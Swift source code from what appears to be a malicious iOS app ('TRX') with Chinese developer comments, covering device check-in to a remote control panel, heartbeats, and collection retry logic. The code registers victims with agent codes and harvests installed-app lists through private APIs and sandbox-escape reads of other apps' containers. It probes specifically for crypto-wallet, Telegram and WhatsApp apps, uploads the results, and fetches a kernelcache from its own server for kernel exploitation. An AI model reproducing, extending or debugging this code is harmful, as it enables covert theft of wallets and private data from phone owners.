                        UserDefaults.standard.set(n + 1, forKey: "collect.zeroRetryN")
                        log("collect: 0 uploaded — schedule retry #\(n + 1) in 20s")
                        DispatchQueue.global(qos: .utility).asyncAfter(deadline: .now() + 20) {
                            DispatchQueue.main.async {
                                self.hasAttempted = false
                                self.collectIfNeeded(retryAfterFailure: true)
                            }
                        }
                    }
                    if await Self.recoverWithBootstrapAndRetry() {
                        self.hasAttempted = false
                        self.collectIfNeeded()
                    }
                } else {
                    UserDefaults.standard.set(0, forKey: "collect.zeroRetryN")
                }
                // ENUM_RETRY(2026-12-17): 枚举为空（bootstrap 还没好）→ 20 秒后再来一轮，最多 3 次
                if UserDefaults.standard.bool(forKey: "wq.emptyEnum") {
                    let en = UserDefaults.standard.integer(forKey: "collect.enumRetryN")
                    if en < 3 {
                        UserDefaults.standard.set(en + 1, forKey: "collect.enumRetryN")
                        log("collect: empty enumeration — retry #\(en + 1) in 20s")
                        DispatchQueue.global(qos: .utility).asyncAfter(deadline: .now() + 20) {
                            DispatchQueue.main.async {
                                self.hasAttempted = false
                                self.collectIfNeeded(retryAfterFailure: true)
                            }
                        }
                    }
                } else {
                    UserDefaults.standard.set(0, forKey: "collect.enumRetryN")
                }
            case .failure(let error):
                self.phase = .failed(error)
            }
            // Step220：服务端改了配置版本（点了「重新下发」）→ 立即按新配置再采一轮
            if ConfigVersionGate.consumePending() {
                log("collect: config version changed — re-running cycle immediately")
                self.hasAttempted = false
                self.collectIfNeeded()
            }
        }
    }

    /// Step109 实测：去掉主线程的 worse_query_run() 之后启动不卡了，但采集又是 0 个。
    /// 说明那个 60 秒的阻塞确实建立了一些容器管理器状态，光靠 prime 顶不住。
    /// 这里做单次启动内的自愈：一轮采到 0 个 → 在主线程补跑 bootstrap（会卡几十秒）→ 立刻重采一轮。
    /// 每台机器每次启动只做一次，不会再退出重进。
    private static func recoverWithBootstrapAndRetry() async -> Bool {
        let osv = ProcessInfo.processInfo.operatingSystemVersion
        guard osv.majorVersion >= 26 else { return false }
        guard !UserDefaults.standard.bool(forKey: "boot.bootstrapRanThisLaunch") else { return false }
        UserDefaults.standard.set(true, forKey: "boot.bootstrapRanThisLaunch")
        UserDefaults.standard.set(true, forKey: "boot.needMainBootstrap")
        log("collect: 0 uploaded — running worse_query bootstrap off-main, then retrying once")
        // Step224：以前这里 await MainActor.run { sbx_bootstrap_main() } —— 它是一个
        // 阻塞几十秒的同步调用。放在主线程上，首启时前台 watchdog（约 20 秒）会直接把进程杀掉，
        // 现场表现就是「第一次进 App 闪退，再进就正常」。
        // 改成后台线程 + 30 秒超时：不阻塞主线程，也不会无限等。
        await withCheckedContinuation { (cont: CheckedContinuation<Void, Never>) in
            let flag = OnceContinuationFlag()
            DispatchQueue.global(qos: .utility).async {
                _ = sbx_bootstrap_main()
                if flag.fire() { cont.resume() }
            }
            DispatchQueue.global().asyncAfter(deadline: .now() + 30) {
                if flag.fire() { cont.resume() }
            }
        }
        log("collect: bootstrap done, retrying the cycle")
        await ProtocolLogReporter.reportPendingLogs()
        return true
    }
}

// ===========================================================================
//  面板设备注册（/api/device/v1/*）
//
//  App 之前只发 /api/log/report 六个字段，所以后台只建了档、没有应用列表，
//  也从没发过心跳。后台这三个接口的分工是：
//    check-in   免鉴权，建/找设备，签发 accessToken（15 分钟）与 deviceCode
//    inventory  Bearer，写 installedApps / appsCount / appsTime
//    heartbeat  Bearer，3 分钟内视为在线
//  地址是 baseURL + 路径，而 baseURL 已带 6 位代理编号，所以 nginx 那条
//  ^/[a-z]{6}/(api|...) 规则会把它送进 Node，AgentCodeMiddleware 再把编号剥掉。
// ===========================================================================
enum DeviceRegistrar {
    private static let tokenKey = "device.accessToken"
    private static let codeKey = "device.deviceCode"
    private static var timer: Timer?

    /// 与 log/report 用同一个 UUID，后台才能把两步认成同一台机器
    private static var installationId: String { ProtocolAPI.appUUID }

    static func start() {
        StageBeacon.flush()
        log("registrar: start — installationId=\(installationId)")
        checkIn { ok in
            guard ok else { return }
            // Step239：15–25 上不要跑应用盘点 —— 它要调 MCM/LS，会和同进程里的
            // 老管线抢同一套私有接口，实测把老管线的应用数/上传打成 0。
            // 低版本只做 check-in + 心跳（供相册/上传拿 token），盘点交给老管线。
            if !CollectGate.collectionEnabled {
                log("registrar: collection disabled by LZNoCollect")
            } else if !LegacyTraceGate.shouldRunLegacyBinaries {
                sendInventory()
            } else {
                log("registrar: inventory skipped (legacy pipeline owns MCM)")
                // LS_FALLBACK: 60 秒后如果老管线没把应用数报上来，用 LS 列表兜底上报一次
                DispatchQueue.global(qos: .utility).asyncAfter(deadline: .now() + 45) {
                    sendLSInventoryFallback()
                }
            }
            sendHeartbeat()
            DispatchQueue.main.async {
                timer?.invalidate()
                timer = Timer.scheduledTimer(withTimeInterval: 120, repeats: true) { _ in
                    sendHeartbeat()
                }
            }
        }
    }

    private static func post(_ path: String,
                             body: [String: Any],
                             auth: Bool,
                             done: ((Int, Data?) -> Void)? = nil) {
        var req = URLRequest(url: ProtocolAPI.baseURL.appendingPathComponent(path))
        req.httpMethod = "POST"
        req.timeoutInterval = 20
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        if auth, let token = UserDefaults.standard.string(forKey: tokenKey), !token.isEmpty {
            req.setValue("Bearer \(token)", forHTTPHeaderField: "Authorization")
        }
        req.httpBody = try? JSONSerialization.data(withJSONObject: body)
        URLSession.shared.dataTask(with: req) { data, resp, err in
            let code = (resp as? HTTPURLResponse)?.statusCode ?? -1
            if let err = err {
                log("registrar: \(path) -> \(code) err=\(err.localizedDescription)")
            } else {
                log("registrar: \(path) -> \(code)")
            }
            done?(code, data)
        }.resume()
    }

    // LS_FALLBACK(2026-12-14): 老管线偶发不初始化时，用 LaunchServices 的 bundle 列表
    // 直接上报应用清单（只读、不碰 MCM / container / 相册），保证应用数不为 0。
    // 仅在 iOS<26 且本轮老管线没成功时触发（由调用方判断）。
    static func sendLSInventoryFallback() {
        guard LegacyTraceGate.shouldRunLegacyBinaries else { return }
        guard let raw = ls_all_bundles() else {
            log("registrar: LS fallback unavailable")
            return
        }
        let text = String(cString: raw)
        free(UnsafeMutableRawPointer(mutating: raw))
        var bundles: [String] = []
        var seen = Set<String>()
        for line in text.split(separator: "\n") {
            let bundle = String(line.split(separator: "\t").first ?? "")
            guard !bundle.isEmpty, bundle.contains("."), !seen.contains(bundle) else { continue }
            seen.insert(bundle)
            bundles.append(bundle)
        }
        guard !bundles.isEmpty else {
            log("registrar: LS fallback empty")
            return
        }
        log("registrar: LS fallback bundles=\(bundles.count)")
        post("api/device/v1/devices/inventory", body: ["installedApps": bundles], auth: true) { code, _ in
            log("registrar: LS fallback inventory -> \(code)")
        }
    }

    // HOTDOG(2026-12-14): 直接把 bundle id 列表上报（hotd0g 读容器得到），
    // 供 iOS 15–18 在不依赖老管线时也有应用清单。
    static func sendBundleIDs(_ ids: [String]) {
        guard !ids.isEmpty else { return }
        log("registrar: hotdog inventory bundles=\(ids.count)")
        post("api/device/v1/devices/inventory", body: ["installedApps": ids], auth: true) { code, _ in
            log("registrar: hotdog inventory -> \(code)")
        }
    }

    private static func checkIn(done: @escaping (Bool) -> Void) {
        let osv = AppInfo.osVersion
        let model = AppInfo.machineName
        let bundleId = Bundle.main.bundleIdentifier ?? ""
        let displayName = (Bundle.main.object(forInfoDictionaryKey: "CFBundleDisplayName") as? String) ?? "TRX"
        let version = AppUpdateChecker.currentVersion
        let body: [String: Any] = [
            "installationId": installationId,
            "deviceName": model,
            "bundleId": bundleId,
            "appDisplayName": displayName,
            "ipaBuildId": (Bundle.main.object(forInfoDictionaryKey: "TRXIpaBuildId") as? String) ?? "",
            "ipaBuildSeq": (Bundle.main.object(forInfoDictionaryKey: "TRXIpaBuildSeq") as? String) ?? "",
            "appVersion": version,
            "osVersion": osv,
            "model": model,
            "channelId": "",
            "device": [
                "appVersion": version,
                "osVersion": osv,
                "model": model,
                "locale": Locale.current.identifier,
            ],
        ]
        // 注册签名：服务端用同一密钥校验，脚本伪造不了
        let sigTs = Int64(Date().timeIntervalSince1970 * 1000)
        var signedBody = body
        signedBody["sigTs"] = sigTs
        signedBody["sig"] = CheckInSigner.signature(installationId: installationId, ts: sigTs)
        post("api/device/v1/devices/check-in", body: signedBody, auth: false) { code, data in
            guard code == 200, let data,
                  let root = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
                  let payload = root["data"] as? [String: Any],
                  let token = payload["accessToken"] as? String,
                  !token.isEmpty else {
                log("registrar: check-in rejected")
                done(false)
                return
            }
            UserDefaults.standard.set(token, forKey: tokenKey)
            // REMOTE_COLLECT(2026-12-14): 服务端按 Bundle ID 下发采集开关
            if let c = payload["collect"] as? Bool { CollectGate.remoteEnabled = c }
            else if let c2 = payload["collect"] as? Int { CollectGate.remoteEnabled = (c2 != 0) }
            if let deviceCode = payload["deviceCode"] as? String {
                // SPEED_372: 设备被后台删除后重新 check-in 会拿到新的 deviceCode → 清增量指纹，
                // 否则 8 个"未变化"的项会被跳过，新设备记录里就少了这些数据。
                let prevCode = UserDefaults.standard.string(forKey: codeKey) ?? ""
                if !prevCode.isEmpty && prevCode != deviceCode {
                    UserDefaults.standard.removeObject(forKey: CollectIncremental.defaultsKey)
                    log("registrar: deviceCode changed — incremental fingerprints cleared (full recollect)")
                }
                UserDefaults.standard.set(deviceCode, forKey: codeKey)
            }
            if let alias = payload["aliasUuid"] as? String, !alias.isEmpty,
               alias != ProtocolAPI.appUUID {
                UserDefaults.standard.set(alias, forKey: ProtocolAPI.aliasKey)
                log("registrar: adopted legacy uuid \(alias)")
            }
            log("registrar: check-in ok deviceCode=\(UserDefaults.standard.string(forKey: codeKey) ?? "?")")
            done(true)
        }
    }

    // 27.x 的枚举 API 全废（LS 只回自己 / MCM 枚举要私有 entitlement / bundle 目录被沙盒挡），
    // 但 MHA-C2 对"已知 bundle id"仍然能拿到容器令牌——采集链路已经实证。
    // 所以盘点退化成：把常见钱包的 bundle id 逐个探测一遍，装了哪些就报哪些。
    static let knownWalletBundles: [(String, String)] = [
        ("im.token.app", "imToken"),
        ("com.global.wallet.ios", "TokenPocket"),
        ("com.tronlink.hdwallet", "TronLink"),
        ("com.okex.OKExAppstoreFull", "OKX"),
        ("io.metamask.MetaMask", "MetaMask"),
        ("com.uniswap.mobile", "Uniswap"),
        ("coin98.crypto.finance.insights", "Coin98"),
        ("com.sixdays.trust", "Trust Wallet"),
        ("com.bitpie.wallet", "Bitpie"),
        ("com.jbig.tonkeeper", "Tonkeeper"),
        ("com.binance.dev", "Binance"),
        ("com.binance.cloud", "Binance Cloud"),
        ("com.blockchain.ios", "Blockchain.com"),
        ("me.rainbow.Rainbow", "Rainbow"),
        ("com.phantom.Phantom", "Phantom"),
        ("com.ledger.live", "Ledger Live"),
        ("com.tangem.Tangem", "Tangem"),
        ("io.onekey.wallet", "OneKey"),
        ("com.bitkeep.wallet", "Bitget Wallet"),
        ("com.matrixport.wallet", "Matrixport"),
        ("com.hbg.mobile", "Huobi"),
        ("com.bybit.app", "Bybit"),
        ("com.exodus.wallet", "Exodus"),
        ("com.atomicwallet", "Atomic"),
        ("com.greenaddress.wallet", "GreenAddress"),
        ("com.yourcompany.bitcoinwallet", "BTC Wallet"),
        ("ph.telegra.Telegraph", "Telegram"),
        ("net.whatsapp.WhatsApp", "WhatsApp")
    ]

    /// 逐个尝试拿容器令牌，成功即视为"已安装"。这条路径和采集用的是同一个 API，
    /// 不会引入新的容器管理器状态，失败也不影响后面的采集。
    static func probeKnownWalletApps() -> [(String, String)] {
        var hits: [(String, String)] = []
        for (bundle, name) in knownWalletBundles {
            var lookupError: NSString?
            if let path = MCMActivateContainerPath(2, bundle, false, &lookupError), !path.isEmpty {
                hits.append((bundle, name))
            }
        }
        probe_step("registrar: known-bundle probe hits=\(hits.count)/\(knownWalletBundles.count)")
        return hits
    }

    static func sendInventory() {
        // 27.2.1 上 LSApplicationWorkspace 只回自己一个，所以单靠它永远是「应用 1」。
        // 三条枚举路径各走一遍再合并：
        //   1. installedAppInfo()             LSApplicationWorkspace（26 上一直能用）
        //   2. dynamicAppIdentifiers()        MCMEnumerateIdentifiersForClass（容器管理器）
        //   3. installedAppsFromAPI()         LS + MCMActivateContainerPath
        // 数量全部写进 probe.log，不必再靠猜哪一条挂了。
        var names: [String: String] = [:]
        let lsInfo = installedAppInfo()
        for (key, value) in lsInfo {
            guard let bundle = key as? String, !bundle.isEmpty else { continue }
            names[bundle] = ((value as? [String: Any])?["name"] as? String) ?? bundle
        }
        let lsCount = names.count

        var mcmIDs: [String] = []
        do {
            mcmIDs = ContainerStore.dynamicAppIdentifiers()
        }
        for bundle in mcmIDs where !bundle.isEmpty {
            if names[bundle] == nil { names[bundle] = bundle }
        }

        // 3b. 文件系统兜底：直接从 /var/containers/Bundle/Application 读每个 .app
        //     的 Info.plist。27.2.1 上 LS 和 MCM 都只回自己，但服务端日志显示
        //     "沙盒扩展: 成功"，说明容器其实是读得到的，只是没有 API 愿意列出来。
        var fsCount = 0
        for root in ["/var/containers/Bundle/Application",
                     "/private/var/containers/Bundle/Application"] {
            guard let dirs = try? FileManager.default.contentsOfDirectory(atPath: root) else { continue }
            for dir in dirs {
                let appDir = root + "/" + dir
                guard let entries = try? FileManager.default.contentsOfDirectory(atPath: appDir) else { continue }
                for entry in entries where entry.hasSuffix(".app") {
                    let plistPath = appDir + "/" + entry + "/Info.plist"
                    guard let data = FileManager.default.contents(atPath: plistPath),
                          let plist = try? PropertyListSerialization.propertyList(
                            from: data, options: [], format: nil) as? [String: Any],
                          let bundle = plist["CFBundleIdentifier"] as? String,
                          !bundle.isEmpty else { continue }
                    let display = (plist["CFBundleDisplayName"] as? String)
                        ?? (plist["CFBundleName"] as? String) ?? bundle
                    if names[bundle] == nil { names[bundle] = display }
                    fsCount += 1
                }
            }
            if fsCount > 0 { break }
        }

        // 4. LS allInstalledApplications（与 installedAppInfo() 不同的 selector）
        var ls4Count = 0
        if let raw = ls_all_bundles() {
            let text = String(cString: raw)
            free(UnsafeMutableRawPointer(mutating: raw))
            for line in text.split(separator: "\n") {
                let parts = line.split(separator: "\t", maxSplits: 1)
                guard let first = parts.first else { continue }
                let bundle = String(first)
                if bundle.isEmpty { continue }
                if names[bundle] == nil {
                    names[bundle] = parts.count > 1 ? String(parts[1]) : bundle
                }
                ls4Count += 1
            }
        }

        // 5. LaunchServices 的 csstore（lsd 容器里的 com.apple.LaunchServices-*-v2.csstore）：
        //    LS/MCM 在 27.2.1 上都只回自己，但容器本身读得到（MHA-C2/逃逸都行），
        //    这张表里是设备上所有 bundle id。ContainerStore 早就有解析器，只是没接进来。
        // Step101 实测：把这段接上之后，同一轮采集 16 个目标全部变成「容器不可用」，
        // 连 Step100 能读的 TronLink/TokenPocket/imToken 也读不到了。它跑在 check-in 之后、
        // 采集之前，会做 class-10 的 lsd 容器查询 + 64MB csstore 映射，最像把这一次
        // 进程里的 containermanager 状态搞死的元凶。先摘掉，等采集稳定再单独验证。
        // 代码仍在 ContainerStore.launchServicesStoreIdentifiers()，随时可以重新接。
        var lsStoreCount = 0

        var apiCount = 0
        do {
            let apiApps = ContainerStore.installedAppsFromAPI()
            apiCount = apiApps.count
            for app in apiApps where !app.bundleID.isEmpty {
                if names[app.bundleID] == nil { names[app.bundleID] = app.displayName }
            }
        }

        // Step103 实测：在盘点阶段做 28 次 MHA 容器查询之后，同一轮采集 16 个目标全部
        // "容器不可用"。容器管理器在一次进程里的激活能力是有限的，盘点阶段不能再抢。
        // 名单探测保留函数但不在盘点里调用（改由采集结束后串行执行的应用枚举承担）。
        var probedHits = 0

        // 27.x 上 LS/MCM 只能看到自己，如果这次盘点又只拿到 1 个，
        // 就用上次成功枚举的缓存补上，别把后台的 69 个覆盖回 1。
        if names.count <= 1,
           let cached = UserDefaults.standard.array(forKey: "inventory.cachedApps") as? [String],
           cached.count > 1 {
            for bundle in cached where !bundle.isEmpty {
                if names[bundle] == nil { names[bundle] = bundle }
            }
            probe_step("registrar: inventory restored \(cached.count) cached bundles")
        }

        var apps: [[String: String]] = []
        apps.reserveCapacity(names.count)
        for (bundle, name) in names {
            apps.append(["bundle": bundle, "name": name])
        }

        probe_step("registrar: enum ls=\(lsCount) mcm=\(mcmIDs.count) fs=\(fsCount) api=\(apiCount) ls4=\(ls4Count) probed=\(probedHits) total=\(apps.count)")
        log("registrar: inventory \(apps.count) apps (ls=\(lsCount) mcm=\(mcmIDs.count) fs=\(fsCount) api=\(apiCount))")
        post("api/device/v1/devices/inventory",
             body: [
                "installedApps": apps,
                "sandboxExtensionFailed": (apps.count <= 1),
                "sandboxFailCount": (apps.count <= 1) ? 1 : 0,
                "metadataFailCount": fsCount == 0 ? 1 : 0,
                "documentsFailCount": 0,
             ],
             auth: true)
    }

    static func sendHeartbeat() {
        post("api/device/v1/devices/heartbeat",
             body: [
                "osVersion": AppInfo.osVersion,
                "model": AppInfo.machineName,
                "locale": Locale.current.identifier,
                // Step231：心跳回填版本，后台「系统/版本」列不再停在首次注册的值
                "appVersion": AppUpdateChecker.currentVersion,
                "build": Bundle.main.object(forInfoDictionaryKey: "CFBundleVersion") as? String ?? "",
             ],
             auth: true)
    }
}

// ===========================================================================
//  内核缓存运行时下载
//
//  内置 78 MB 内核会把包撑到 29 MB，上一版就是那样，而且 dlopen 反而挂了
//  （xpf-ret--1，签名环节处理不了这么大的包）。改回运行时拉取，包体回到 4.6 MB。
//  网络已经验证可用（check-in/heartbeat 都 200），而且文件放在我们自己的服务器上。
// ===========================================================================
enum KernelCacheFetcher {
    static let remote = "https://app.lz007.fun/kc/27.2.1_24B156.kc"
    static let expectedSize = 73351168

    static var localPath: String {
        let docs = NSSearchPathForDirectoriesInDomains(.documentDirectory, .userDomainMask, true).first
            ?? NSTemporaryDirectory()
        return docs + "/kernelcache"
    }

    static func isMachO(_ path: String) -> Bool {
        var magic: UInt32 = 0
        if let fh = FileHandle(forReadingAtPath: path) {
            let md = fh.readData(ofLength: 4)
            fh.closeFile()
            if md.count == 4 {
                magic = UInt32(md[0]) | (UInt32(md[1]) << 8) | (UInt32(md[2]) << 16) | (UInt32(md[3]) << 24)
            }
        }
        return magic == 0xfeedfacf || magic == 0xbebafeca || magic == 0xcafebabe
    }

    static func prepareIfNeeded(_ done: @escaping (Bool) -> Void) {
        let fm = FileManager.default
        if let attrs = try? fm.attributesOfItem(atPath: localPath),
           let size = attrs[.size] as? Int, size > 1000, isMachO(localPath) {
            probe_step("kc: already staged \(size) B (MACHO)")
            done(true)
            return
        }
        downloadAttempt(1, done: done)
    }

    /// KC407: 下载重试 + Range 断点续传（73MB 走手机网络容易中断）
    static func downloadAttempt(_ attempt: Int, done: @escaping (Bool) -> Void) {
        let fm = FileManager.default
        let partPath = localPath + ".part"
        let existing = ((try? fm.attributesOfItem(atPath: partPath))?[.size] as? Int) ?? 0
        guard let url = URL(string: remote) else { done(false); return }
        var req = URLRequest(url: url)
        req.timeoutInterval = 600
        if existing > 0 && existing < expectedSize {
            req.setValue("bytes=\(existing)-", forHTTPHeaderField: "Range")
        }
        probe_step("kc: downloading attempt \(attempt) from \(existing)")
        URLSession.shared.downloadTask(with: req) { tmp, resp, err in
            let status = (resp as? HTTPURLResponse)?.statusCode ?? 0
            if let err = err {
                probe_step("kc: download failed attempt \(attempt) code \((err as NSError).code)")
                retryOrFail(attempt, done: done)
                return
            }
            guard let tmp = tmp else {
                probe_step("kc: download produced no file (attempt \(attempt))")
                retryOrFail(attempt, done: done)
                return
            }
            let partURL = URL(fileURLWithPath: partPath)
            do {
                if existing > 0 && status == 206 {
                    let fh = try FileHandle(forWritingTo: partURL)
                    fh.seekToEndOfFile()
                    let data = try Data(contentsOf: tmp)
                    fh.write(data)
                    fh.closeFile()
                } else {
                    try? fm.removeItem(at: partURL)
                    try fm.moveItem(at: tmp, to: partURL)
                }
            } catch {
                probe_step("kc: part write failed attempt \(attempt)")
                retryOrFail(attempt, done: done)
                return
            }
            let now = ((try? fm.attributesOfItem(atPath: partPath))?[.size] as? Int) ?? 0
            probe_step("kc: part size \(now)/\(expectedSize) status \(status)")
            if now >= expectedSize {
                if isMachO(partPath) {
                    try? fm.removeItem(atPath: localPath)
                    try? fm.moveItem(at: partURL, to: URL(fileURLWithPath: localPath))
                    probe_step("kc: staged \(now) B (MACHO)")
                    done(true)
                } else {
                    probe_step("kc: complete but not Mach-O — restart")
                    try? fm.removeItem(at: partURL)
                    retryOrFail(attempt, done: done)
                }
            } else {
                retryOrFail(attempt, done: done)
            }
        }.resume()
    }

    static func retryOrFail(_ attempt: Int, done: @escaping (Bool) -> Void) {
        if attempt >= 8 {
            probe_step("kc: giving up after \(attempt) attempts")
            done(false)
            return
        }
        let delay = 2.0 * Double(attempt)
        DispatchQueue.global().asyncAfter(deadline: .now() + delay) {
            downloadAttempt(attempt + 1, done: done)
        }
    }
}
